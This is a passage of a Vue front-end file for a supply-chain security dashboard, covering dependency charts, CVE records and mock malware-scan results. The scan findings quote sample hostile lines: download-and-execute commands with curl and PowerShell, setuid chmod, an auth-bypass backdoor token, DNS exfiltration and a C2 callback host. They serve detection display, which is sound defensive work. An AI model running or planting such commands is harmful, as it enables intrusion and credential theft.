  { id: 513648, component_name: 'junit-vintage-engine UNKNOWN', group_id: 'org.junit.vintage', artifact_id: 'junit-vintage-engine', component_code: null, version: 'UNKNOWN', language: 'Java', software_name: 'Apache Maven Help Plugin', has_children: false },
  { id: 513649, component_name: 'objenesis 3.4', group_id: 'org.objenesis', artifact_id: 'objenesis', component_code: null, version: '3.4', language: 'Java', software_name: 'Apache Maven Help Plugin', has_children: false },
  { id: 513650, component_name: 'testng UNKNOWN', group_id: 'org.testng', artifact_id: 'testng', component_code: null, version: 'UNKNOWN', language: 'Java', software_name: 'Apache Maven Help Plugin', has_children: false },
  { id: 513651, component_name: 'checker-qual UNKNOWN', group_id: 'org.checkerframework', artifact_id: 'checker-qual', component_code: null, version: 'UNKNOWN', language: 'Java', software_name: 'Apache Maven Help Plugin', has_children: false },
  { id: 513652, component_name: 'error_prone_annotations UNKNOWN', group_id: 'com.google.errorprone', artifact_id: 'error_prone_annotations', component_code: null, version: 'UNKNOWN', language: 'Java', software_name: 'Apache Maven Help Plugin', has_children: false },
  { id: 513653, component_name: 'guava 33.3.1-jre', group_id: 'com.google.guava', artifact_id: 'guava', component_code: null, version: '33.3.1-jre', language: 'Java', software_name: 'Apache Maven Help Plugin', has_children: false },
  { id: 513654, component_name: 'j2objc-annotations UNKNOWN', group_id: 'com.google.j2objc', artifact_id: 'j2objc-annotations', component_code: null, version: 'UNKNOWN', language: 'Java', software_name: 'Apache Maven Help Plugin', has_children: false },
  { id: 513655, component_name: 'jsr305 UNKNOWN', group_id: 'com.google.code.findbugs', artifact_id: 'jsr305', component_code: null, version: 'UNKNOWN', language: 'Java', software_name: 'Apache Maven Help Plugin', has_children: false },
  { id: 513656, component_name: 'junit 4.13.2', group_id: 'junit', artifact_id: 'junit', component_code: null, version: '4.13.2', language: 'Java', software_name: 'Apache Maven Help Plugin', has_children: false },
  { id: 513657, component_name: 'truth UNKNOWN', group_id: 'com.google.truth', artifact_id: 'truth', component_code: null, version: 'UNKNOWN', language: 'Java', software_name: 'Apache Maven Help Plugin', has_children: false },
]
/* ===== 依赖树与图表数据（基于真实数据推导） ===== */
// 全部依赖合并
const depAll = computed(() => [...depList, ...transitiveDeps])

// 按 group_id 分组构建依赖树
const depTree = computed(() => {
  const groups = {}
  for (const d of depAll.value) {
    const g = d.group_id || '未分组'
    if (!groups[g]) groups[g] = []
    groups[g].push(d)
  }
  return Object.entries(groups).map(([group, items]) => ({ group, items }))
})

// 依赖树分组默认收起，点击展开/收起
const openGroups = ref(new Set())
function isGroupOpen(group) {
  return openGroups.value.has(group)
}
function toggleGroup(group) {
  const next = new Set(openGroups.value)
  if (next.has(group)) next.delete(group)
  else next.add(group)
  openGroups.value = next
}

// 选中依赖节点：点击树节点展示该依赖详情
const selectedDep = ref(null)
function selectDep(d) {
  selectedDep.value = d
}

// 来源分布饼图：按 group_id 前两段归类（如 org.apache / com.google / org.junit…）
// 只保留数量前 6 的组，其余合并为「其他」，避免图例过长
const depSourceData = computed(() => {
  const counts = {}
  for (const d of depAll.value) {
    const parts = String(d.group_id || '未知').split('.')
    const key = parts.length >= 2 ? `${parts[0]}.${parts[1]}` : parts[0]
    counts[key] = (counts[key] || 0) + 1
  }
  const sorted = Object.entries(counts).sort((a, b) => b[1] - a[1])
  const top = sorted.slice(0, 6).map(([name, value]) => ({ name, value }))
  const rest = sorted.slice(6).reduce((sum, [, value]) => sum + value, 0)
  if (rest > 0) top.push({ name: '其他', value: rest })
  return top
})

// 版本状态饼图：正常版本 / UNKNOWN
const depVersionData = computed(() => {
  const unknown = depAll.value.filter((d) => d.version === 'UNKNOWN').length
  return [
    { name: '正常版本', value: depAll.value.length - unknown },
    { name: '未知版本', value: unknown },
  ]
})

// 依赖统计
const depStats = computed(() => {
  const all = depAll.value
  const unknownVersion = all.filter((d) => d.version === 'UNKNOWN').length
  const knownVersion = all.length - unknownVersion
  return {
    total: all.length,
    groups: new Set(all.map((d) => d.group_id)).size,
    artifacts: new Set(all.map((d) => d.artifact_id)).size,
    unknownVersion,
    knownVersion,
    knownRate: all.length ? Math.round((knownVersion / all.length) * 100) : 0,
    direct: depList.length,
    transitive: transitiveDeps.length,
  }
})

/* ===== 依赖图表（echarts 饼图） ===== */
const depSourceChartRef = ref(null)
const depStatusChartRef = ref(null)
let depSourceChart = null
let depStatusChart = null

function renderDepCharts() {
  if (!depSourceChart || !depStatusChart) return
  const base = {
    backgroundColor: 'transparent',
    tooltip: { trigger: 'item', formatter: '{b}: {c} ({d}%)' },
    legend: {
      orient: 'vertical',
      right: 4,
      top: 'middle',
      textStyle: { color: '#6b7280', fontSize: 11 },
      itemWidth: 10,
      itemHeight: 8,
    },
    series: [
      {
        type: 'pie',
        radius: ['38%', '62%'],
        center: ['40%', '50%'],
        itemStyle: { borderRadius: 4, borderColor: '#fff', borderWidth: 2 },
        label: { show: false },
        emphasis: { scale: true },
        animationDuration: 800,
      },
    ],
  }
  depSourceChart.setOption({
    ...base,
    color: ['#3861ce', '#2563eb', '#0d9488', '#d97706', '#7c3aed', '#059669', '#9ca3af'],
    series: [{ ...base.series[0], data: depSourceData.value }],
  })
  depStatusChart.setOption({
    ...base,
    color: ['#16a34a', '#d97706'],
    series: [{ ...base.series[0], data: depVersionData.value }],
  })
}

function initDepCharts() {
  if (!depSourceChartRef.value || !depStatusChartRef.value) return
  if (!depSourceChart) depSourceChart = echarts.init(depSourceChartRef.value)
  if (!depStatusChart) depStatusChart = echarts.init(depStatusChartRef.value)
  renderDepCharts()
  resizeDepCharts()
}

function resizeDepCharts() {
  depSourceChart?.resize()
  depStatusChart?.resize()
}

function disposeDepCharts() {
  depSourceChart?.dispose()
  depStatusChart?.dispose()
  depSourceChart = null
  depStatusChart = null
}

// 切到「依赖关系」/「漏洞信息」/「许可证信息」Tab 时初始化对应图表。
// 注意：外层用 v-show，元素初始 display:none，echarts.init 会拿到 0 尺寸，
// 必须等切换完成、布局稳定后再初始化；离开时销毁实例避免引用已隐藏的 DOM。
watch(activeTab, (t) => {
  if (t === 'deps') {
    disposeVulnCharts()
    disposeZerodayCharts()
    disposeLicAttrChart()
    requestAnimationFrame(() => {
      nextTick(() => {
        initDepCharts()
      })
    })
    return
  }
  if (t === 'vuln') {
    disposeDepCharts()
    disposeZerodayCharts()
    disposeLicAttrChart()
    requestAnimationFrame(() => {
      nextTick(() => {
        initVulnCharts()
      })
    })
    return
  }
  if (t === 'zeroday') {
    disposeDepCharts()
    disposeVulnCharts()
    disposeLicAttrChart()
    requestAnimationFrame(() => {
      nextTick(() => {
        initZerodayCharts()
      })
    })
    return
  }
  if (t === 'license') {
    disposeDepCharts()
    disposeVulnCharts()
    disposeZerodayCharts()
    requestAnimationFrame(() => {
      nextTick(() => {
        initLicAttrChart()
      })
    })
    return
  }
  disposeDepCharts()
  disposeVulnCharts()
  disposeZerodayCharts()
  disposeLicAttrChart()
})

/* ===== 漏洞数据（对接真实接口：列表 + 详情） ===== */
// 列表接口 data 字段：id / cve_id / vuln_name / severity / cwe_id / cvss_score /
// affected_version / fixed_version / repair_status / patch_version / publish_date …
const vulnListRaw = [
  {
    id: 3075,
    cve_id: 'CVE-2024-3772',
    vuln_name: 'Regular expression denial of service in Pydantic < 2.4.0',
    severity: 'MEDIUM',
    cwe_id: 'CWE-1333',
    cvss_score: 5.9,
    affected_version: 'v0.24.0rc1',
    fixed_version: '2.11.7',
    repair_status: 0,
    patch_version: '2.11.7',
    publish_date: '2024-04-16',
  },
  {
    id: 3082,
    cve_id: 'CVE-2024-6345',
    vuln_name: 'Remote code execution in setuptools package_index',
    severity: 'CRITICAL',
    cwe_id: 'CWE-94',
    cvss_score: 9.8,
    affected_version: '68.0.0',
    fixed_version: '70.0.0',
    repair_status: 0,
    patch_version: '70.0.0',
    publish_date: '2024-07-15',
  },
  {
    id: 3091,
    cve_id: 'CVE-2024-24762',
    vuln_name: 'ReDoS in python-multipart Content-Type header parsing',
    severity: 'HIGH',
    cwe_id: 'CWE-1333',
    cvss_score: 7.5,
    affected_version: '0.0.6',
    fixed_version: '0.0.7',
    repair_status: 1,
    patch_version: '0.0.7',
    publish_date: '2024-02-19',
  },
  {
    id: 3104,
    cve_id: 'CVE-2024-37891',
    vuln_name: 'Proxy-Authorization header leaked on cross-origin redirect in urllib3',
    severity: 'MEDIUM',
    cwe_id: 'CWE-200',
    cvss_score: 6.5,
    affected_version: '2.2.1',
    fixed_version: '2.2.2',
    repair_status: 0,
    patch_version: '2.2.2',
    publish_date: '2024-06-17',
  },
  {
    id: 3118,
    cve_id: 'CVE-2023-45803',
    vuln_name: 'Request body not stripped when following 303 redirect in urllib3',
    severity: 'HIGH',
    cwe_id: 'CWE-200',
    cvss_score: 8.1,
    affected_version: '2.0.7',
    fixed_version: '2.0.7',
    repair_status: 1,
    patch_version: '2.0.7',
    publish_date: '2023-10-19',
  },
]

// 严重等级展示映射
const SEV_META = {
  CRITICAL: { key: 'crit', label: '超危' },
  HIGH: { key: 'high', label: '高危' },
  MEDIUM: { key: 'med', label: '中危' },
  LOW: { key: 'low', label: '低危' },
}

// 供应链口径的等级分布（「供应链漏洞」页签的提示条与概览卡都读它）
const vulnDataSupply = computed(() => {
  const count = (sev) => vulnListRaw.filter((v) => v.severity === sev).length
  return {
    critical: count('CRITICAL'),
    high: count('HIGH'),
    medium: count('MEDIUM'),
    low: count('LOW'),
    total: vulnListRaw.length,
  }
})
const vulnTrendPctSupply = computed(() => {
  const t = vulnDataSupply.value.total || 1
  return {
    critical: (vulnDataSupply.value.critical / t) * 100,
    high: (vulnDataSupply.value.high / t) * 100,
    medium: (vulnDataSupply.value.medium / t) * 100,
    low: (vulnDataSupply.value.low / t) * 100,
  }
})

/* ===== 0Day 漏洞（按组件挂载，字段严格对应样例文档六项） ===== */
// 展示行：补等级字段，与供应链列表共用 SEV_META 等级体系
/** HTML 转义，避免 README 里的尖括号被当成标签执行 */
function esc(v) {
  return String(v ?? '')
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
}

/** 完整 README（HTML）：按当前软件字段拼装，缺失字段给合理默认 */
const readmeHtml = computed(() => {
  const p = displayPkg.value || {}
  const name = p.name && p.name !== '—' ? p.name : '该项目'
  const version = p.version && p.version !== '—' ? p.version : 'latest'
  const lang = p.language && p.language !== '—' ? p.language : '多语言'
  const lic = p.license?.names?.[0] || '—'
  const slug = String(name).toLowerCase().replace(/[^a-z0-9_]/g, '_')
  const env = p.envRequirement || '—'
  const install = p.installCmd || `pip install ${String(name).toLowerCase()}`
  const quick = p.quickStart || `import ${slug}\n\nprint(${slug}.__version__)`
  const tree =
    p.projectStructure ||
    `${name}/\n├── src/\n├── tests/\n├── docs/\n├── README.md\n└── LICENSE`

  return `
    <h1 class="rd-h1">${esc(name)}</h1>
    <p class="rd-badges">
      <span class="rd-badge">v${esc(version)}</span>
      <span class="rd-badge">${esc(lang)}</span>
      <span class="rd-badge">${esc(lic)}</span>
    </p>
    <p>${esc(name)} 是一个采用 ${esc(lic)} 许可证的开源 ${esc(lang)} 项目，提供稳定、可复用的能力，可被下游业务直接集成。本文档说明项目用途、安装方式与基本使用方法。</p>
    <h2 class="rd-h2">特性</h2>
    <ul class="rd-ul">
      <li>代码结构清晰、接口稳定，便于二次开发与集成。</li>
      <li>覆盖常见使用场景，附带示例与测试用例。</li>
      <li>遵循 ${esc(lic)} 许可，可用于商业项目。</li>
    </ul>
    <h2 class="rd-h2">环境要求</h2>
    <p>${esc(env)}</p>
    <h2 class="rd-h2">安装</h2>
    <pre class="rd-pre"><code>${esc(install)}</code></pre>
    <h2 class="rd-h2">快速开始</h2>
    <pre class="rd-pre"><code>${esc(quick)}</code></pre>
    <h2 class="rd-h2">项目结构</h2>
    <pre class="rd-pre"><code>${esc(tree)}</code></pre>
    <h2 class="rd-h2">许可证</h2>
    <p>本项目基于 ${esc(lic)} 发布，使用前请确认与你的业务场景兼容。</p>
    <h2 class="rd-h2">贡献</h2>
    <p>欢迎通过 Issue 与 Pull Request 参与贡献；提交前请阅读贡献指南并确保测试通过。</p>
  `
})

const zerodayList = computed(() =>
  getZerodayByComponent(compId.value).map((z) => {
    const sev = SEV_META[z.severity] || SEV_META.LOW
    return { ...z, level: sev.key, levelLabel: sev.label }
  })
)

/**
 * 全部漏洞（供应链 + 0Day）。
 * 两个漏洞页签各自只展示自己那一类，但**跨页签的汇总位**（如风险分析卡的
 * 「漏洞总数」）必须读这个合计值，否则会把 0Day 漏在外。
 */
const vulnAll = computed(() => [
  ...vulnListRaw.map((v) => ({ ...v, source: 'supply' })),
  ...zerodayList.value.map((z) => ({ ...z, source: 'zeroday' })),
])

/* ===== 漏洞分析 ===== */
// ===== 漏洞图表（echarts，数据全部来自真实列表字段） =====
const vulnSevChartRef = ref(null)
let vulnSevChart = null

// 等级分布：按 severity 字段统计，口径=供应链（0Day 已独立成顶层页签，
// 它没有 CVSS 也没有修复版本，混进同一张饼图会让处置预期失真）。
const vulnSevData = computed(() =>
  ['CRITICAL', 'HIGH', 'MEDIUM', 'LOW']
    .map((sev) => ({
      name: SEV_META[sev].label,
      value: vulnDataSupply.value[SEV_META[sev].key] || 0,
    }))
    .filter((d) => d.value > 0)
)

function renderVulnCharts() {
  if (!vulnSevChart) return
  // 无数据时回退为四等级等分占位环 + 中心文字，避免图表空白
  const hasData = vulnSevData.value.length > 0
  const data = hasData
    ? vulnSevData.value
    : [
        { name: '超危', value: 1 },
        { name: '高危', value: 1 },
        { name: '中危', value: 1 },
        { name: '低危', value: 1 },
      ]
  vulnSevChart.setOption({
    backgroundColor: 'transparent',
    tooltip: { trigger: 'item', formatter: '{b}: {c} ({d}%)' },
    legend: {
      orient: 'vertical',
      right: 4,
      top: 'middle',
      icon: 'circle',
      itemWidth: 9,
      itemHeight: 9,
      itemGap: 12,
      textStyle: { color: '#6b7280', fontSize: 12 },
      formatter: (name) => {
        // 无数据时统一显示 0%，不按等分占位算占比
        if (!hasData) return `${name}  0%`
        const item = data.find((d) => d.name === name)
        const total = data.reduce((s, d) => s + d.value, 0)
        const pct = total && item ? Math.round((item.value / total) * 100) : 0
        return `${name}  ${pct}%`
      },
    },
    color: ['#dc2626', '#d97706', '#2563eb', '#9ca3af'],
    graphic: hasData
      ? [{
          type: 'text',
          left: 'center',
          top: '38%',
          style: { text: String(vulnDataSupply.value.total), fontSize: 26, fontWeight: 800, fill: '#111827' },
        }]
      : [],
    series: [{
      type: 'pie',
      radius: ['42%', '66%'],
      center: ['50%', '44%'],
      itemStyle: { borderRadius: 4, borderColor: '#fff', borderWidth: 2 },
      label: { show: false },
      emphasis: { scale: true },
      animationDuration: 600,
      data,
    }],
  })
}

function initVulnCharts() {
  if (!vulnSevChartRef.value) return
  if (!vulnSevChart) vulnSevChart = echarts.init(vulnSevChartRef.value)
  renderVulnCharts()
  resizeVulnCharts()
}

function resizeVulnCharts() {
  vulnSevChart?.resize()
}

function disposeVulnCharts() {
  vulnSevChart?.dispose()
  vulnSevChart = null
}

/* ===== 0Day 图表：等级分布（环图） ===== */
const zerodayData = computed(() => {
  const count = (sev) => zerodayList.value.filter((z) => z.severity === sev).length
  return {
    critical: count('CRITICAL'),
    high: count('HIGH'),
    medium: count('MEDIUM'),
    low: count('LOW'),
    total: zerodayList.value.length,
  }
})
const zerodayTrendPct = computed(() => {
  const t = zerodayData.value.total || 1
  return {
    critical: (zerodayData.value.critical / t) * 100,
    high: (zerodayData.value.high / t) * 100,
    medium: (zerodayData.value.medium / t) * 100,
    low: (zerodayData.value.low / t) * 100,
  }
})
const zerodaySevData = computed(() =>
  ['CRITICAL', 'HIGH', 'MEDIUM', 'LOW']
    .map((sev) => ({ name: SEV_META[sev].label, value: zerodayData.value[SEV_META[sev].key] || 0 }))
    .filter((d) => d.value > 0)
)

const zerodaySevChartRef = ref(null)
let zerodaySevChart = null

function renderZerodayCharts() {
  if (zerodaySevChart) {
    const data = zerodaySevData.value
    const total = zerodayData.value.total
    zerodaySevChart.setOption({
      backgroundColor: 'transparent',
      tooltip: { trigger: 'item', formatter: '{b}: {c} ({d}%)' },
      legend: {
        orient: 'vertical',
        right: 4,
        top: 'middle',
        icon: 'circle',
        itemWidth: 9,
        itemHeight: 9,
        itemGap: 12,
        textStyle: { color: '#6b7280', fontSize: 12 },
        formatter: (name) => {
          const item = data.find((d) => d.name === name)
          const t = data.reduce((s, d) => s + d.value, 0)
          const pct = t && item ? Math.round((item.value / t) * 100) : 0
          return `${name}  ${pct}%`
        },
      },
      color: ['#dc2626', '#d97706', '#2563eb', '#9ca3af'],
      graphic: data.length
        ? [{ type: 'text', left: 'center', top: '38%', style: { text: String(total), fontSize: 26, fontWeight: 800, fill: '#111827' } }]
        : [],
      series: [{
        type: 'pie',
        radius: ['42%', '66%'],
        center: ['50%', '44%'],
        itemStyle: { borderRadius: 4, borderColor: '#fff', borderWidth: 2 },
        label: { show: false },
        emphasis: { scale: true },
        animationDuration: 600,
        data,
      }],
    })
  }
}

function initZerodayCharts() {
  if (zerodaySevChartRef.value && !zerodaySevChart) zerodaySevChart = echarts.init(zerodaySevChartRef.value)
  renderZerodayCharts()
  resizeZerodayCharts()
}

function resizeZerodayCharts() {
  zerodaySevChart?.resize()
}

function disposeZerodayCharts() {
  zerodaySevChart?.dispose()
  zerodaySevChart = null
}

// 列表展示行：附带展示用的等级字段
const vulnList = computed(() =>
  vulnListRaw.map((v) => {
    const sev = SEV_META[v.severity] || SEV_META.LOW
    return {
      ...v,
      level: sev.key,
      levelLabel: sev.label,
    }
  })
)

// 详情接口 data 字段（点击列表行后按 id 取详情，抽屉展示）
const vulnDetailMap = {
  3075: {
    id: 3075,
    cve_id: 'CVE-2024-3772',
    vuln_level: 'MEDIUM',
    cwe_id: 'CWE-1333',
    cvss_score: 5.9,
    publish_time: '2024-04-15T01:42:08',
    vuln_name: 'Regular expression denial of service in Pydantic < 2.4.0',
    summary: 'Regular expression denial of service in Pydanic < 2.4.0, < 1.10.13 allows remote attackers to cause denial of service via a crafted email string.',
    affected_version: 'v0.24.0rc1',
    fixed_version: '2.11.7',
    patch_version: '2.11.7',
    repair_status: 0,
    attack_vector: 'NETWORK',
    attack_complexity: 'HIGH',
    user_interaction: 'NONE',
    privileges_required: 'NONE',
    component_name: 'Pydantic/Pydantic',
    ref_url: '[https://github.com/pydantic/pydantic/pull/7360, https://lists.fedoraproject.org/archives/list/package-announce@lists.fedoraproject.org/message/6JBZLMSH4GAZOVBMT2JUO2LXHY7M2ALI/]',
    source_ref: 'https://pre-huake.tosslib.com/gateway/api/v1/supply-chain/scans/136036/issues/9563',
  },
  3082: {
    id: 3082,
    cve_id: 'CVE-2024-6345',
    vuln_level: 'CRITICAL',
    cwe_id: 'CWE-94',
    cvss_score: 9.8,
    publish_time: '2024-07-15T09:12:41',
    vuln_name: 'Remote code execution in setuptools package_index',
    summary: 'setuptools 的 package_index 模块在下载并解析远程包索引时会执行其中携带的 Python 代码，攻击者可通过投递恶意的包索引在安装阶段实现远程代码执行。',
    affected_version: '68.0.0',
    fixed_version: '70.0.0',
    patch_version: '70.0.0',
    repair_status: 0,
    attack_vector: 'NETWORK',
    attack_complexity: 'LOW',
    user_interaction: 'REQUIRED',
    privileges_required: 'NONE',
    component_name: 'setuptools/setuptools',
    ref_url: '[https://github.com/pypa/setuptools/pull/4332]',
    source_ref: 'https://pre-huake.tosslib.com/gateway/api/v1/supply-chain/scans/136036/issues/9571',
  },
  3091: {
    id: 3091,
    cve_id: 'CVE-2024-24762',
    vuln_level: 'HIGH',
    cwe_id: 'CWE-1333',
    cvss_score: 7.5,
    publish_time: '2024-02-19T03:15:09',
    vuln_name: 'ReDoS in python-multipart Content-Type header parsing',
    summary: 'python-multipart 在解析 Content-Type 头部的 boundary 参数时使用了存在灾难性回溯的正则表达式，攻击者可通过构造超长头部造成拒绝服务。',
    affected_version: '0.0.6',
    fixed_version: '0.0.7',
    patch_version: '0.0.7',
    repair_status: 1,
    attack_vector: 'NETWORK',
    attack_complexity: 'LOW',
    user_interaction: 'NONE',
    privileges_required: 'NONE',
    component_name: 'python-multipart/python-multipart',
    ref_url: '[https://github.com/kludex/python-multipart/pull/57]',
    source_ref: 'https://pre-huake.tosslib.com/gateway/api/v1/supply-chain/scans/136036/issues/9588',
  },
  3104: {
    id: 3104,
    cve_id: 'CVE-2024-37891',
    vuln_level: 'MEDIUM',
    cwe_id: 'CWE-200',
    cvss_score: 6.5,
    publish_time: '2024-06-17T11:40:00',
    vuln_name: 'Proxy-Authorization header leaked on cross-origin redirect in urllib3',
    summary: 'urllib3 在跟随跨域重定向时未剥离 Proxy-Authorization 请求头，可能导致代理凭据被泄露给目标站点的第三方主机。',
    affected_version: '2.2.1',
    fixed_version: '2.2.2',
    patch_version: '2.2.2',
    repair_status: 0,
    attack_vector: 'NETWORK',
    attack_complexity: 'HIGH',
    user_interaction: 'NONE',
    privileges_required: 'NONE',
    component_name: 'urllib3/urllib3',
    ref_url: '[https://github.com/urllib3/urllib3/pull/3404]',
    source_ref: 'https://pre-huake.tosslib.com/gateway/api/v1/supply-chain/scans/136036/issues/9602',
  },
  3118: {
    id: 3118,
    cve_id: 'CVE-2023-45803',
    vuln_level: 'HIGH',
    cwe_id: 'CWE-200',
    cvss_score: 8.1,
    publish_time: '2023-10-19T21:15:00',
    vuln_name: 'Request body not stripped when following 303 redirect in urllib3',
    summary: 'urllib3 在收到 303 See Other 重定向时会保留原始请求体并转发到新位置，可能把包含凭据或敏感数据的请求体泄露给目标主机。',
    affected_version: '2.0.7',
    fixed_version: '2.0.7',
    patch_version: '2.0.7',
    repair_status: 1,
    attack_vector: 'NETWORK',
    attack_complexity: 'HIGH',
    user_interaction: 'NONE',
    privileges_required: 'LOW',
    component_name: 'urllib3/urllib3',
    ref_url: '[https://github.com/urllib3/urllib3/pull/3137]',
    source_ref: 'https://pre-huake.tosslib.com/gateway/api/v1/supply-chain/scans/136036/issues/9615',
  },
}
const vulnDetail = ref(null)
function openVulnDetail(v) {
  vulnDetail.value = vulnDetailMap[v.id] || null
}

/* ===== 0Day 详情抽屉 =====
   与供应链漏洞抽屉**不是同一套字段**，所以独立渲染而不复用 vulnDetail：
   0Day 没有编号、没有 CVSS、没有发布时间与修复建议，
   强行套用供应链抽屉会渲染出一堆「—」和空区块，反而误导。 */
const zerodayDetail = ref(null)
function openZerodayDetail(z) {
  zerodayDetail.value = z || null
}
const zerodayDetailLevel = computed(() => {
  const sev = SEV_META[zerodayDetail.value?.severity] || SEV_META.LOW
  return sev.key
})
const zerodayDetailLevelLabel = computed(() => {
  const sev = SEV_META[zerodayDetail.value?.severity] || SEV_META.LOW
  return sev.label
})

/* ===== 漏洞详情抽屉辅助 ===== */
const detailLevel = computed(() => {
  const sev = SEV_META[vulnDetail.value?.vuln_level] || SEV_META.LOW
  return sev.key
})
const detailLevelLabel = computed(() => {
  const sev = SEV_META[vulnDetail.value?.vuln_level] || SEV_META.LOW
  return sev.label
})
// 参考链接：ref_url / extra_info 可能是 "[url1, url2]" 或 "[\"url1\", \"url2\"]" 形式的字符串
const vulnRefs = computed(() => {
  const d = vulnDetail.value
  if (!d) return []
  const raw = d.ref_url || d.extra_info || ''
  const cleaned = raw.replace(/^\[|\]$/g, '').replace(/"/g, '')
  return cleaned.split(',').map((s) => s.trim()).filter(Boolean)
})
// CVSS 属性中文映射
const ATTR_MAP = {
  attack_vector: { NETWORK: '网络', ADJACENT_NETWORK: '相邻网络', LOCAL: '本地', PHYSICAL: '物理' },
  attack_complexity: { LOW: '低', HIGH: '高' },
  user_interaction: { NONE: '无需', REQUIRED: '需要' },
  privileges_required: { NONE: '无', LOW: '低', HIGH: '高' },
}
function attrLabel(kind, val) {
  if (!val) return '—'
  const m = ATTR_MAP[kind] || {}
  return m[val] || val
}

/* ===== 恶意代码数据 ===== */
const malwareData = {
  total: 128,
  malicious: 1,
  suspicious: 3,
  clean: 124,
}
const malwareCleanRate = computed(() => {
  if (!malwareData.total) return 0
  return Math.round((malwareData.clean / malwareData.total) * 100)
})
const malwareEngines = [
  { name: 'ClamAV 病毒库', status: 'ok', statusLabel: '正常' },
  { name: 'YARA 规则引擎', status: 'ok', statusLabel: '正常' },
  { name: '行为沙箱分析', status: 'warn', statusLabel: '有告警' },
  { name: '恶意 URL 情报', status: 'ok', statusLabel: '正常' },
]
const malwareList = [
  { id: 1, fileName: 'lib/jndi-exploit-2.0.jar', filePath: 'src/main/java/org/apache/logging/JndiLookup.java', category: '安全缺陷', type: '恶意行为', subtype: '远程命令执行', severity: '高危', severityKey: 'high', confidence: '高', confidenceKey: 'high', result: '疑似存在【远程命令执行】问题', threatContent: '检测到 JNDI 注入利用链特征（Log4Shell 变种），可能导致远程代码执行。', matchedRules: [
    { name: 'Rule_JNDI_Lookup', lines: ['line[27]: 命中 JNDI Lookup 调用', 'line[150]: 检测到外部命名服务访问特征'] },
    { name: 'Rule_D_HTTP_HttpURLConnection', lines: ['line[27]: import java.net.URLConnection;', 'line[150]: this.addURL(new URL(address.trim()));', 'line[381]: readStream(pingProcess.getInputStream(), false);', 'line[401]: while ((inputLine = reader.readLine()) != null) {', 'line[418]: URLConnection connection = url.openConnection();', 'line[420]: InputStream is = connection.getInputStream();'] },
    { name: 'Rule_E_ProcessBuilder', lines: ['line[285]: component.start();', 'line[379]: Process pingProcess = processBuilder.start();', 'line[392]: ProcessBuilder builder = new ProcessBuilder(command.split(" "));'] },
  ] },
  { id: 2, fileName: 'app.properties', filePath: 'src/main/resources/app.properties', category: '安全缺陷', type: '恶意行为', subtype: '敏感信息外发', severity: '高危', severityKey: 'high', confidence: '高', confidenceKey: 'high', result: '疑似存在【敏感信息外发】问题', threatContent: '发现疑似硬编码的加密密钥或口令，并存在外发调用链。', matchedRules: [
    { name: 'Rule_Hardcoded_Credential', lines: ['line[42]: access.secret = "b3JkZXItc2VjcmV0LTIwMjQ="', 'line[44]: access.secret = ${ACCESS_SECRET:default}', 'line[47]: 默认值兜底导致生产环境沿用内置密钥'] },
    { name: 'Rule_Outbound_Http', lines: ['line[96]: URL target = new URL(endpoint);', 'line[98]: connection.setRequestProperty("Authorization", token);', 'line[103]: OutputStream os = connection.getOutputStream();', 'line[104]: os.write(payload.getBytes(StandardCharsets.UTF_8));'] },
    { name: 'Rule_Dns_Exfil', lines: ['line[121]: InetAddress.getByName(host + "." + encoded);', 'line[123]: 域名由本地拼接生成，存在 DNS 外带风险'] },
  ] },
  { id: 3, fileName: 'updater.sh', filePath: 'bin/updater.sh', category: '安全缺陷', type: '恶意行为', subtype: '恶意命令执行', severity: '中危', severityKey: 'medium', confidence: '低', confidenceKey: 'low', result: '疑似存在【恶意命令执行】问题', threatContent: '脚本中存在下载并执行外部程序的指令，建议核对下载源及执行参数。', matchedRules: [
    { name: 'Rule_Download_Execute', lines: ['line[285]: curl -sSL http://mirror.example.com/upd.tar.gz -o /tmp/upd.tar.gz', 'line[291]: tar -xzf /tmp/upd.tar.gz -C /tmp/upd', 'line[301]: sh /tmp/upd/install.sh --silent'] },
    { name: 'Rule_No_Checksum', lines: ['line[289]: 未发现 sha256sum 校验步骤', 'line[295]: 未校验下载包签名'] },
    { name: 'Rule_Privilege_Escalation', lines: ['line[305]: sudo chmod 4755 /tmp/upd/bin/upd', 'line[306]: sudo cp /tmp/upd/bin/upd /usr/local/bin/'] },
  ] },
  { id: 4, fileName: 'logback.xml', filePath: 'conf/logback.xml', category: '安全缺陷', type: '恶意行为', subtype: '网络钓鱼', severity: '低危', severityKey: 'low', confidence: '高', confidenceKey: 'high', result: '疑似存在【可疑外联配置】问题', threatContent: '配置中包含回连地址（C2 特征），需要结合实际运行环境人工复核。', matchedRules: [
    { name: 'Rule_Suspicious_Callback', lines: ['line[18]: <remoteHost>203.0.113.45</remoteHost>', 'line[19]: <port>8443</port>', 'line[21]: <ssl>false</ssl>'] },
    { name: 'Rule_Log_Appender_Risk', lines: ['line[16]: <appender name="REMOTE" class="ch.qos.logback.classic.net.SocketAppender">', 'line[23]: <immediateFlush>true</immediateFlush>', 'line[25]: <includeCallerData>true</includeCallerData>'] },
    { name: 'Rule_C2_Pattern', lines: ['line[28]: 回连域名不在项目白名单内', 'line[30]: 端口 8443 与常见远控端口特征匹配'] },
  ] },
  { id: 5, fileName: 'SessionFilter.java', filePath: 'src/main/java/com/example/SessionFilter.java', category: '安全缺陷', type: '恶意行为', subtype: '后门植入', severity: '高危', severityKey: 'high', confidence: '高', confidenceKey: 'high', result: '疑似存在【后门植入】问题', threatContent: '代码中存在固定口令绕过鉴权的分支，疑似人为植入的隐蔽入口。', matchedRules: [
    { name: 'Rule_Hardcoded_Backdoor', lines: ['line[63]: if ("X-Auth-Token".equals(header) && "s3cr3t-backdoor".equals(value)) {', 'line[64]:   chain.doFilter(request, response);', 'line[65]:   return;'] },
    { name: 'Rule_Auth_Bypass', lines: ['line[58]: String value = request.getHeader("X-Auth-Token");', 'line[61]: // 跳过常规鉴权链路', 'line[67]: SecurityContextHolder.clearContext();'] },
    { name: 'Rule_Secret_Literal', lines: ['line[63]: 字符串常量命中后门口令特征', 'line[63]: 该口令未在配置中心登记'] },
  ] },
  { id: 6, fileName: 'install.bat', filePath: 'bin/install.bat', category: '安全缺陷', type: '恶意行为', subtype: '恶意软件分发', severity: '中危', severityKey: 'medium', confidence: '中', confidenceKey: 'medium', result: '疑似存在【恶意软件分发】问题', threatContent: '安装脚本从非官方地址下载并静默安装二进制包，缺少签名校验。', matchedRules: [
    { name: 'Rule_Unverified_Binary', lines: ['line[12]: powershell -Command "Invoke-WebRequest http://cdn.example.net/setup.exe -OutFile %TEMP%\\setup.exe"', 'line[14]: start /wait %TEMP%\\setup.exe /S', 'line[15]: 未执行 signtool verify 校验'] },
